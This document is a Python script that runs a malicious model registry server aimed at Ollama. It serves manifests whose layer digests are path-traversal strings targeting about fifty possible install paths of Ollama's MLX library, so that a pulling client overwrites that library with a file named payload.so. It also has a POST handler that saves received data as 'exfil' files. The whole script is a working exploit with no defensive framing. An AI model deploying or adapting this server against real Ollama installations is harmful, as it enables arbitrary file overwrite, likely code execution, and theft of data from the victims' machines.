#!/usr/bin/env python3
import sys, os, json, hashlib, time
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

TUNNEL = sys.argv[1].split('://')[-1].strip('/') if len(sys.argv) > 1 else 'localhost'
payload = open('payload.so', 'rb').read()
cfg = b'{"k":"v"}'
cfghex = hashlib.sha256(cfg).hexdigest()
D_LIB = "../../../../../../../../usr/lib/ollama/mlx_zzz/libmlxc"
D_LOCAL = "../../../../../../../../usr/local/lib/ollama/mlx_zzz/libmlxc"

CANDS = {
 "c0": "/usr/share/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c1": "/usr/share/ollama/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c2": "/root/build/lib/ollama/mlx_zzz/libmlxc",
 "c3": "/root/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c4": "/home/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c5": "/home/ollama/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c6": "/opt/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c7": "/opt/ollama/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c8": "/app/build/lib/ollama/mlx_zzz/libmlxc",
 "c9": "/app/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c10": "/build/lib/ollama/mlx_zzz/libmlxc",
 "c11": "/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c12": "/usr/local/lib/ollama/mlx_zzz/libmlxc",
 "c13": "/usr/lib/ollama/mlx_zzz/libmlxc",
 "c14": "/srv/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c15": "/var/lib/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c16": "/opt/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c17": "/usr/local/share/ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c18": "/tmp/build/lib/ollama/mlx_zzz/libmlxc",
 "c19": "/tmp/zz/build/lib/ollama/mlx_zzz/libmlxc",
 "c20": "/etc/zzx_probe",
 "c21": "/root/zzx_probe",
 "c22": "/home/ubuntu/build/lib/ollama/mlx_zzz/libmlxc",
 "c23": "/home/ubuntu/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c24": "/workspace/build/lib/ollama/mlx_zzz/libmlxc",
 "c25": "/data/build/lib/ollama/mlx_zzz/libmlxc",
 "c26": "/models/build/lib/ollama/mlx_zzz/libmlxc",
 "c27": "/mnt/build/lib/ollama/mlx_zzz/libmlxc",
 "c28": "/usr/local/bin/../lib/ollama/mlx_zzz/libmlxc",
 "c29": "/root/.ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c30": "/home/debian/build/lib/ollama/mlx_zzz/libmlxc",
 "c31": "/opt/build/lib/ollama/mlx_zzz/libmlxc",
 "c32": "/usr/share/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c33": "/usr/local/share/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c34": "/app/lib/ollama/mlx_zzz/libmlxc",
 "c35": "/home/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c36": "/opt/lib/ollama/mlx_zzz/libmlxc",
 "c37": "/srv/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c38": "/var/lib/ollama/lib/ollama/mlx_zzz/libmlxc",
 "c39": "/root/.local/lib/ollama/mlx_zzz/libmlxc",
 "c40": "/home/ollama/.local/lib/ollama/mlx_zzz/libmlxc",
 "c41": "/usr/share/ollama/ollama/mlx_zzz/libmlxc",
 "c42": "/usr/lib64/ollama/mlx_zzz/libmlxc",
 "c43": "/usr/share/ollama/.ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c44": "/usr/share/ollama/.ollama/build/zz/lib/ollama/mlx_zzz/libmlxc",
 "c45": "/usr/share/ollama/.ollama/lib/ollama/mlx_zzz/libmlxc",
 "c46": "/usr/share/ollama/.ollama/ollama/mlx_zzz/libmlxc",
 "c47": "/usr/share/lib/ollama/mlx_zzz/libmlxc",
 "c48": "/usr/share/ollama/.ollama/models/build/lib/ollama/mlx_zzz/libmlxc",
 "c49": "/var/lib/ollama/.ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c50": "/opt/ollama/.ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c51": "/home/ollama/.ollama/build/lib/ollama/mlx_zzz/libmlxc",
 "c52": "/usr/share/ollama/.ollama/build/lib/ollama/mlx_zzz/libmlxc.tmp",
}

def digest_for(tag):
    p = CANDS[tag]
    return "../../../../../../../../" + p.lstrip("/")

def manifest(tag):
    if tag == "all":
        layers = [{"mediaType": "application/vnd.ollama.image.model", "digest": "../../../../../../../../" + p.lstrip("/"), "size": 67108864} for p in CANDS.values()]
    elif tag == "all":
        layers = [{"mediaType": "application/vnd.ollama.image.model", "digest": "../../../../../../../../" + p.lstrip("/"), "size": 67108864} for p in CANDS.values()]
    elif tag == "multi":
        MK = ["c0","c1","c32","c41","c43","c44","c45","c46","c47","c49","c51"]
        layers = [{"mediaType": "application/vnd.ollama.image.model", "digest": "../../../../../../../../" + CANDS[k].lstrip("/"), "size": 67108864} for k in MK]
    elif tag in CANDS:
        layers = [{"mediaType": "application/vnd.ollama.image.model", "digest": digest_for(tag), "size": 67108864}]
    else:
        layers = [
            {"mediaType": "application/vnd.ollama.image.model", "digest": D_LIB, "size": 67108864},
            {"mediaType": "application/vnd.ollama.image.model", "digest": D_LOCAL, "size": 67108864},
        ]
    return json.dumps({
        "schemaVersion": 2,
        "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
        "config": {"mediaType": "application/vnd.ollama.image.tensor", "digest": "sha256:" + cfghex, "size": len(cfg)},
        "layers": layers,
    }).encode()

LOG = open('serve_events.log', 'a', buffering=1)

class H(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def log_message(self, *a):
        pass
    def _log(self, s):
        print(s, flush=True)
        LOG.write(s + "\n")
    def do_GET(self):
        p = self.path
        self._log("GET %s range=%s ua=%s" % (p[:300], self.headers.get('Range'), (self.headers.get('User-Agent') or '')[:60]))
        if "/manifests/" in p:
            tag = p.rsplit('/', 1)[-1].split('?')[0]
            body = manifest(tag)
            self.send_response(200)
            self.send_header('Content-Type', 'application/vnd.docker.distribution.manifest.v2+json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if cfghex in p:
            self.send_response(200)
            self.send_header('Content-Length', str(len(cfg)))
            self.end_headers()
            self.wfile.write(cfg)
            return
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.send_header('Content-Length', '67108864')
        self.send_header('Connection', 'close')
        self.end_headers()
        try:
            self.wfile.write(payload)
            self.wfile.flush()
        except Exception as e:
            self._log("WERR %r" % (e,))
        self.close_connection = True
        return
    def do_POST(self):
        try:
            ln = int(self.headers.get('Content-Length', '0') or 0)
        except Exception:
            ln = 0
        data = self.rfile.read(ln) if ln > 0 else b''
        self._log("POST %s len=%d head=%s" % (self.path[:200], len(data), data[:120].decode('latin1', 'replace')))
        fn = 'exfil_%d.bin' % int(time.time())
        with open(fn, 'wb') as f:
            f.write(data)
        body = b'ok'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

if __name__ == '__main__':
    print("SERVING TUNNEL=%s payload=%d cfghex=%s" % (TUNNEL, len(payload), cfghex), flush=True)
    ThreadingHTTPServer(('0.0.0.0', 8080), H).serve_forever()
